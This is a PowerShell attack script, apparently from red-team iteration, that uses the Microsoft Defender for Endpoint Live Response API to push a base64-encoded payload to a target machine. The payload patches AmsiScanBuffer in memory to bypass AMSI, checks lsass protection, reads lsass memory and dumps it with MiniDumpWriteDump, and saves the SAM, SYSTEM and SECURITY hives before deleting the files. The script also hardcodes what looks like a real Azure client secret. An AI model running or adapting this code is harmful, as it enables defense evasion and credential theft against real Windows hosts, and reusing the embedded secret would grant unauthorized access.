# Iter8 AMSI Bypass + MiniDump on ws1 (Defender RT=True)
param(
    [string]$AppId = "38c8e1eb-13be-4d80-9310-728d782c1e37",
    [string]$TenantId = "a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9",
    [string]$ClientSecret = "wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD"
)

[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
$ErrorActionPreference = "Continue"

$escapedSecret = [uri]::EscapeDataString($ClientSecret)
$tokenBody = "grant_type=client_credentials&client_id=$AppId&client_secret=$escapedSecret&resource=https://api.securitycenter.microsoft.com"
$tokenResp = Invoke-RestMethod -Method POST -Uri "https://login.microsoftonline.com/$TenantId/oauth2/token" -Body $tokenBody -ContentType "application/x-www-form-urlencoded"
$token = $tokenResp.access_token
$hdrs = @{ "Authorization" = "Bearer $token"; "Content-Type" = "application/json" }
Write-Output "[AUTH] OK"

# Build AMSI bypass + dump payload for ws1
# Key difference: bypass AMSI FIRST, then Add-Type the dump code
$payloadLines = @(
    '$ErrorActionPreference = "Continue"'
    'Write-Output "=== WS1 AMSI+DUMP (RT=True) ==="'
    'Write-Output "Host: $env:COMPUTERNAME | PID: $PID"'
    ''
    '# Step 1: AMSI bypass FIRST'
    'Write-Output "`n[AMSI_BYPASS]"'
    'try {'
    '    $cs = "using System; using System.Runtime.InteropServices; public class AB3 { [DllImport(`"kernel32.dll`")] public static extern IntPtr GetProcAddress(IntPtr h, string n); [DllImport(`"kernel32.dll`")] public static extern IntPtr LoadLibrary(string n); [DllImport(`"kernel32.dll`")] public static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint np, out uint op); public static string P() { IntPtr lib = LoadLibrary(`"amsi.dll`"); if (lib == IntPtr.Zero) return `"LOAD_FAIL`"; IntPtr addr = GetProcAddress(lib, `"AmsiScanBuffer`"); if (addr == IntPtr.Zero) return `"GETPROC_FAIL`"; byte[] orig = new byte[6]; Marshal.Copy(addr, orig, 0, 6); string origHex = BitConverter.ToString(orig); uint op; bool vpOk = VirtualProtect(addr, (UIntPtr)6, 0x40, out op); if (!vpOk) return `"VP_FAIL`"; byte[] patch = new byte[] { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 }; Marshal.Copy(patch, 0, addr, 6); byte[] v = new byte[6]; Marshal.Copy(addr, v, 0, 6); VirtualProtect(addr, (UIntPtr)6, op, out op); return `"PATCHED orig=`" + origHex + `" new=`" + BitConverter.ToString(v); } }"'
    '    Add-Type -TypeDefinition $cs -Language CSharp'
    '    $r = [AB3]::P()'
    '    Write-Output "  RESULT: $r"'
    '} catch { Write-Output "  ERROR: $_" }'
    ''
    '# Step 2: PPL check (after AMSI bypass)'
    'Write-Output "`n[PPL_CHECK]"'
    'try {'
    '    $cs2 = "using System; using System.Runtime.InteropServices; public class PPL3 { [DllImport(`"ntdll.dll`")] static extern int NtQueryInformationProcess(IntPtr h, int c, ref int v, int l, ref int rl); [DllImport(`"kernel32.dll`", SetLastError=true)] public static extern IntPtr OpenProcess(uint a, bool i, int p); [DllImport(`"kernel32.dll`")] public static extern IntPtr GetCurrentProcess(); [DllImport(`"kernel32.dll`", SetLastError=true)] public static extern bool CloseHandle(IntPtr h); public static string Check(int pid) { IntPtr h = (pid == 0) ? GetCurrentProcess() : OpenProcess(0x1000, false, pid); if (h == IntPtr.Zero) return `"OPEN_FAIL_`" + Marshal.GetLastWin32Error(); int v = 0, rl = 0; int st = NtQueryInformationProcess(h, 61, ref v, 4, ref rl); if (pid != 0) CloseHandle(h); return st == 0 ? `"0x`" + v.ToString(`"X2`") : `"FAIL`"; } }"'
    '    Add-Type -TypeDefinition $cs2 -Language CSharp'
    '    $lsassPid = (Get-Process lsass).Id'
    '    Write-Output "  SELF_PPL=$([PPL3]::Check(0))"'
    '    Write-Output "  LSASS_PPL=$([PPL3]::Check($lsassPid)) (PID=$lsassPid)"'
    '} catch { Write-Output "  ERROR: $_" }'
    ''
    '# Step 3: Memory read test'
    'Write-Output "`n[LSASS_READ]"'
    'try {'
    '    $cs3 = "using System; using System.Runtime.InteropServices; public class LR3 { [DllImport(`"kernel32.dll`", SetLastError=true)] public static extern IntPtr OpenProcess(uint a, bool i, int p); [DllImport(`"kernel32.dll`", SetLastError=true)] public static extern bool ReadProcessMemory(IntPtr h, IntPtr ba, byte[] buf, int sz, out int br); [DllImport(`"kernel32.dll`")] public static extern bool CloseHandle(IntPtr h); public static string Read(int pid, long addr, int sz) { IntPtr h = OpenProcess(0x0010, false, pid); if (h == IntPtr.Zero) return `"OPEN_FAIL_`" + Marshal.GetLastWin32Error(); byte[] buf = new byte[sz]; int br = 0; bool ok = ReadProcessMemory(h, new IntPtr(addr), buf, sz, out br); CloseHandle(h); if (!ok) return `"RPM_FAIL_`" + Marshal.GetLastWin32Error(); string hex = `"`"; for (int i = 0; i < Math.Min(br, 32); i++) hex += buf[i].ToString(`"X2`") + `" `"; return `"OK_`" + br + `"B_`" + hex.Trim(); } }"'
    '    Add-Type -TypeDefinition $cs3 -Language CSharp'
    '    $lsassPid = (Get-Process lsass).Id'
    '    $baseAddr = (Get-Process lsass).MainModule.BaseAddress.ToInt64()'
    '    $readResult = [LR3]::Read($lsassPid, $baseAddr, 64)'
    '    Write-Output "  BASE=0x$($baseAddr.ToString(''X'')) RESULT=$readResult"'
    '} catch { Write-Output "  ERROR: $_" }'
    ''
    '# Step 4: MiniDump via dbghelp.dll'
    'Write-Output "`n[MINIDUMP]"'
    'try {'
    '    $cs4 = "using System; using System.Runtime.InteropServices; public class MD3 { [DllImport(`"dbghelp.dll`", SetLastError=true)] public static extern bool MiniDumpWriteDump(IntPtr h, int pid, IntPtr hFile, int dt, IntPtr ep, IntPtr usp, IntPtr cbp); [DllImport(`"kernel32.dll`", SetLastError=true)] public static extern IntPtr OpenProcess(uint a, bool i, int pid); [DllImport(`"kernel32.dll`", SetLastError=true, CharSet=CharSet.Auto)] public static extern IntPtr CreateFile(string fn, uint a, uint s, IntPtr sa, uint d, uint fa, IntPtr t); [DllImport(`"kernel32.dll`")] public static extern bool CloseHandle(IntPtr h); public static string Dump(int pid, string path) { IntPtr hp = OpenProcess(0x001FFFFF, false, pid); if (hp == IntPtr.Zero) return `"OPEN_FAIL_`" + Marshal.GetLastWin32Error(); IntPtr hf = CreateFile(path, 0x40000000, 0, IntPtr.Zero, 2, 0x80, IntPtr.Zero); if (hf == IntPtr.Zero || hf == new IntPtr(-1)) { CloseHandle(hp); return `"FILE_FAIL_`" + Marshal.GetLastWin32Error(); } bool ok = MiniDumpWriteDump(hp, pid, hf, 2, IntPtr.Zero, IntPtr.Zero, IntPtr.Zero); int e = Marshal.GetLastWin32Error(); CloseHandle(hf); CloseHandle(hp); return ok ? `"DUMP_OK`" : `"DUMP_FAIL_`" + e; } }"'
    '    Add-Type -TypeDefinition $cs4 -Language CSharp'
    '    $lsassPid = (Get-Process lsass).Id'
    '    $dp = "$env:ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads\dbg_$(Get-Random -Maximum 99999).dmp"'
    '    $dResult = [MD3]::Dump($lsassPid, $dp)'
    '    Write-Output "  DUMP_RESULT: $dResult"'
    '    if (Test-Path $dp) {'
    '        $sz = (Get-Item $dp).Length'
    '        $bytes = [System.IO.File]::ReadAllBytes($dp)[0..3]'
    '        $sig = [System.Text.Encoding]::ASCII.GetString($bytes)'
    '        Write-Output "  SIZE: $sz bytes ($([math]::Round($sz/1MB,2)) MB) SIG: $sig"'
    '        Remove-Item $dp -Force'
    '        Write-Output "  CLEANED"'
    '    }'
    '} catch { Write-Output "  ERROR: $_" }'
    ''
    '# Step 5: Reg hive test'
    'Write-Output "`n[REG_HIVE]"'
    'try {'
    '    $dd = "$env:ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads"'
    '    foreach ($h in @("SAM","SYSTEM","SECURITY")) {'
    '        $out = reg save "HKLM\$h" "$dd\$h.hiv" /y 2>&1'
    '        if (Test-Path "$dd\$h.hiv") {'
    '            $sz = (Get-Item "$dd\$h.hiv").Length'
    '            Write-Output "  ${h}= SUCCESS ($sz bytes)"'
    '            Remove-Item "$dd\$h.hiv" -Force'
    '        } else { Write-Output "  ${h}= FAILED ($out)" }'
    '    }'
    '} catch { Write-Output "  ERROR: $_" }'
    ''
    'Write-Output "=== DONE ==="'
)
$payload = $payloadLines -join "`r`n"
$b64Payload = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($payload))
Write-Output "Payload: $($b64Payload.Length) chars"

$cmds = @( @{
    type = "RunScript"
    params = @(
        @{ key = "ScriptName"; value = "st3_b64exec.ps1" },
        @{ key = "Args"; value = $b64Payload }
    )
} )
$body = @{ Commands = $cmds; Comment = "iter8_ws1_amsi_dump" } | ConvertTo-Json -Depth 10

Write-Output "Submitting to ws1..."
try {
    $resp = Invoke-RestMethod -Method POST -Uri "https://api.securitycenter.microsoft.com/api/machines/ac8ab94c0766ec73e0a926b892885564e15e7ec5/runliveresponse" -Headers $hdrs -Body $body
    $actionId = $resp.id
    Write-Output "Action ID: $actionId"
} catch {
    $errBody = ""
    if ($_.Exception.Response) {
        try { $sr = New-Object System.IO.StreamReader($_.Exception.Response.GetResponseStream()); $errBody = $sr.ReadToEnd() } catch {}
    }
    Write-Output "ERROR: $_ | $errBody"
    if ($errBody -match '"id":"([^"]+)"') {
        $existingId = $Matches[1]
        Write-Output "Cancelling $existingId..."
        try {
            $cb = @{ Comment = "cancel for ws1 amsi" } | ConvertTo-Json
            Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$existingId/cancel" -Headers $hdrs -Method POST -Body $cb
            Start-Sleep -Seconds 15
            $resp = Invoke-RestMethod -Method POST -Uri "https://api.securitycenter.microsoft.com/api/machines/ac8ab94c0766ec73e0a926b892885564e15e7ec5/runliveresponse" -Headers $hdrs -Body $body
            $actionId = $resp.id
            Write-Output "Retry Action ID: $actionId"
        } catch { Write-Output "Retry failed: $_"; exit 1 }
    } else { exit 1 }
}

# Wait
$elapsed = 0
while ($elapsed -lt 300) {
    Start-Sleep -Seconds 10
    $elapsed += 10
    try {
        $status = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$actionId" -Headers @{ "Authorization" = "Bearer $token" }
        if ($status.status -eq "Succeeded") {
            $dlLink = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$actionId/GetLiveResponseResultDownloadLink(index=0)" -Headers @{ "Authorization" = "Bearer $token" }
            $resultText = Invoke-RestMethod -Uri $dlLink.value
            Write-Output "`n=== WS1 RESULT ==="
            Write-Output $resultText
            break
        }
        if ($status.status -eq "Failed" -or $status.status -eq "Cancelled") {
            Write-Output "FAILED: $($status.status)"
            if ($status.commands) { Write-Output ($status.commands | ConvertTo-Json -Depth 3) }
            break
        }
    } catch { }
    if ($elapsed % 60 -eq 0) { Write-Output "  Waiting... ${elapsed}s" }
}
if ($elapsed -ge 300) { Write-Output "TIMEOUT at 300s" }
